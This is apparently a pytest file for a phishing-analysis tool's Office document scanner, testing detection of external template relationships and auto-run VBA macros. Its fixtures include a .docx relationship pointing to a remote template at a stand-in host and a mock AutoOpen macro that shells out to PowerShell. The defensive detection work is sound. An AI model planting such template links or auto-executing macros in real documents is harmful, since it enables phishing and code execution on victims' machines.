"""Tests for Office macro and external relationship scanning."""

from __future__ import annotations

import io
import zipfile

from phishtrace.office_scan import scan_office


def _zip_bytes(names: dict[str, bytes]) -> bytes:
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        for name, payload in names.items():
            archive.writestr(name, payload)
    return stream.getvalue()


def test_external_relationship_urls_extracted():
    payload = _zip_bytes(
        {
            "word/document.xml": b"<w:document/>",
            "word/_rels/document.xml.rels": (
                b'<Relationships><Relationship Id="rId1" '
                b'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                b'relationships/attachedTemplate" '
                b'Target="http://evil.example/template.dotm" '
                b'TargetMode="External"/></Relationships>'
            ),
        }
    )
    result = scan_office(payload, "invoice.docx")
    assert "http://evil.example/template.dotm" in result["external_urls"]
    assert result["macros"] is False


def test_scan_office_survives_garbage():
    result = scan_office(b"not an office document", "x.doc")
    assert result["macros"] is False
    assert isinstance(result["notes"], list)


def test_scan_office_flags_macros_via_mock(monkeypatch):
    class FakeParser:
        def __init__(self, *args, **kwargs):
            pass

        def detect_vba_macros(self):
            return True

        def extract_macros(self):
            code = 'Sub AutoOpen()\nShell "powershell -c calc"\nEnd Sub'
            yield ("doc", "stream", "vba", code)

        def close(self):
            pass

    import oletools.olevba as olevba

    import phishtrace.filetype as filetype

    monkeypatch.setattr(olevba, "VBA_Parser", FakeParser)
    monkeypatch.setattr(filetype, "detect_type", lambda data, filename="": "ole2")
    result = scan_office(b"fake ole bytes", "macro.doc")
    assert result["macros"] is True
    assert "AutoOpen" in result["autoexec"]
    assert "Shell" in result["keywords"]
    assert "powershell" in [keyword.lower() for keyword in result["keywords"]]
